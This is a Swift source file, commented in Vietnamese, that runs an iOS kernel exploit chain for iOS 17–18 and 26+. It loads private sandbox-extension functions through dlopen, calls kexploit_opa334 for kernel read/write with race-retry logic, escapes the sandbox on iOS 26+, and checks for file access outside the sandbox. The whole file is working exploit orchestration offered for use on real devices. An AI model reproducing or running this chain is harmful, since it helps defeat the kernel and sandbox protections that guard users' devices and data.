import Foundation
import Darwin

func sandbox_extension_consume(_ token: String) -> Int64? {
    typealias Fn = @convention(c) (UnsafePointer<CChar>?) -> Int64
    guard let lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW) else { return nil }
    defer { dlclose(lib) }
    guard let sym = dlsym(lib, "sandbox_extension_consume") else { return nil }
    let fn = unsafeBitCast(sym, to: Fn.self)
    return fn(token)
}

func sandbox_extension_issue_file(path: String) -> String? {
    typealias Fn = @convention(c) (UnsafePointer<CChar>?, UnsafePointer<CChar>?, Int32, Int32) -> UnsafeMutablePointer<CChar>?
    guard let lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW) else { return nil }
    defer { dlclose(lib) }
    guard let sym = dlsym(lib, "sandbox_extension_issue_file") else { return nil }
    let fn = unsafeBitCast(sym, to: Fn.self)
    guard let ptr = fn("com.apple.app-sandbox.read-write", path, 0, 0) else { return nil }
    defer { free(ptr) }
    return String(cString: ptr)
}

// MARK: - Kernel exploit (iOS 17.0 – 18.7.1)
//
// Luồng lấy quyền ghi của nhánh iOS 17–18 (ghép từ nguồn 3105):
//   STAGE 1: kexploit_opa334()  -> kernel read/write
//   STAGE 2: sandbox_escape()   -> đọc/ghi được ngoài sandbox
//
// iOS 26+ thì bắt buộc escape sandbox mới ghi được; 17–18 chỉ cần kernel R/W là đủ.

enum KernelExploit {

    /// Có cần escape sandbox không (chỉ iOS 26 trở lên).
    static var requiresSandboxEscape: Bool {
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        return ExploitSupportPolicy.requiresSandboxEscape(major: major)
    }

    /// Bản iOS này có đi được nhánh kernel exploit không.
    static func isApplicable(major: Int, minor: Int, patch: Int, build: String) -> Bool {
        return ExploitSupportPolicy.isVerified(major: major, minor: minor, patch: patch, build: build)
    }

    /// Đã thật sự có quyền ghi ngoài sandbox chưa.
    /// Probe này (bên C) tạo/ghi/đọc/xoá file thật trong 2 thư mục chỉ mở được
    /// sau khi escape — không dựa vào "/var/mobile" để tránh báo dương tính giả.
    static func hasSandboxAccess() -> Bool {
#if targetEnvironment(simulator)
        return ProcessInfo.processInfo.arguments.contains("--simulate-access")
#else
        return sandbox_access_is_active() == 1
#endif
    }

    /// Đã có "quyền" hay chưa — dùng cho UI + cảnh báo trước khi patch.
    /// iOS < 26: kernel R/W là đủ. iOS 26+: phải escape sandbox thật.
    static var isActive: Bool {
        let major = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
        if major < 26 {
            return isKernelRWReady
        }
        return hasSandboxAccess()
    }

    /// Kernel read/write đã sẵn sàng (do chính app này bật trong phiên chạy hiện tại).
    static var isKernelRWReady: Bool {
#if targetEnvironment(simulator)
        return false
#else
        return krw_is_ready() == 1
#endif
    }

    /// Số lần tự thử lại khi thua race (0x1f race loss rất hay gặp trên 17.x/18.x).
    private static let maxAttempts = 3

    /// Mã trả về của lần chạy gần nhất (0 = chưa chạy / thành công).
    private(set) static var lastReturnCode: Int32 = 0

    /// Chạy cả chuỗi exploit. Phải gọi ở luồng nền (nặng, 10–30 giây, máy có thể khựng).
    /// Trả về true khi đã có kernel R/W (iOS 17–18) hoặc escape sandbox xong (iOS 26+).
    static func run() -> Bool {
#if targetEnvironment(simulator)
        log("kexploit: không chạy trên Simulator — cần máy thật trong dải hỗ trợ")
        return false
#else
        let version = ProcessInfo.processInfo.operatingSystemVersion
        let needsEscape = requiresSandboxEscape

        // iOS 17–18 chỉ cần kernel R/W. sandbox_escape() ở đây dùng ext_set/
        // ucred của kernelcache 26 — chạy trên 17–18 là ghi vào địa chỉ sai và
        // làm máy respring (app "văng"). Vì vậy TUYỆT ĐỐI không gọi ở nhánh này.
        if !needsEscape {
            guard runKernelExploitWithRetry() else { return false }
            log("kexploit: ===== XONG — kernel R/W đang bật (iOS \(version.majorVersion)) =====")
            return true
        }

        log("kexploit: ===== BƯỚC 1/2: kernel r/w (kexploit_opa334) =====")
        guard runKernelExploitWithRetry() else { return false }

        log("kexploit: ===== BƯỚC 2/2: escape sandbox (iOS 26+) =====")
        let selfProc = proc_self()
        log("kexploit: self_proc=0x\(String(selfProc, radix: 16))")
        guard selfProc != 0 else {
            log("kexploit: THẤT BẠI — proc_self() trả về 0")
            return false
        }

        let sbxRet = sandbox_escape(selfProc)
        if sbxRet == 0, hasSandboxAccess() {
            log("kexploit: OK — đã escape sandbox (đọc/ghi file ngoài app)")
            log("kexploit: ===== XONG — sandbox access đang bật =====")
            return true
        }
        if sbxRet != 0 {
            log("kexploit: THẤT BẠI — sandbox_escape trả về \(sbxRet) (walk ucred/ext_set hoặc patch lỗi)")
        } else {
            log("kexploit: THẤT BẠI — escape báo thành công nhưng probe ghi ngoài sandbox không qua")
        }
        return false
#endif
    }

    /// Chạy kexploit_opa334, tự thử lại khi thua race.
    private static func runKernelExploitWithRetry() -> Bool {
#if targetEnvironment(simulator)
        return false
#else
        for attempt in 1...maxAttempts {
            log("kexploit: lần thử \(attempt)/\(maxAttempts) — kernel r/w…")
            let ret = kexploit_opa334()
            lastReturnCode = ret
            if ret == 0 {
                log("kexploit: OK — đã có kernel read/write")
                return true
            }
            log("kexploit: THẤT BẠI lần \(attempt) — mã \(ret): \(errorDescription(code: ret))")
            guard attempt < maxAttempts else {
                log("kexploit: đã thử \(maxAttempts) lần — dừng. Xem mã lỗi ở trên.")
                return false
            }
            log("kexploit: thua race/offset — chờ 1 giây rồi thử lại…")
            Thread.sleep(forTimeInterval: 1.0)
        }
        return false
#endif
    }

    /// Dịch mã lỗi C sang câu tiếng Việt để người dùng biết hỏng ở đâu.
    static func errorDescription(code: Int32) -> String {
        switch Int(code) {
        case -101:
            return "bản iOS này ngoài dải offset của exploit (offsets_init huỷ)"
        case -102:
            return "không tìm thấy kernel base trong 128MB quanh zv_name (header kernelcache không khớp)"
        case -103:
            return "kernel R/W không hợp lệ sau khi chạy"
        default:
            return "exploit dừng ở bước nội bộ (mã \(code)) — thường là thua race hoặc sai offset SoC"
        }
    }
}
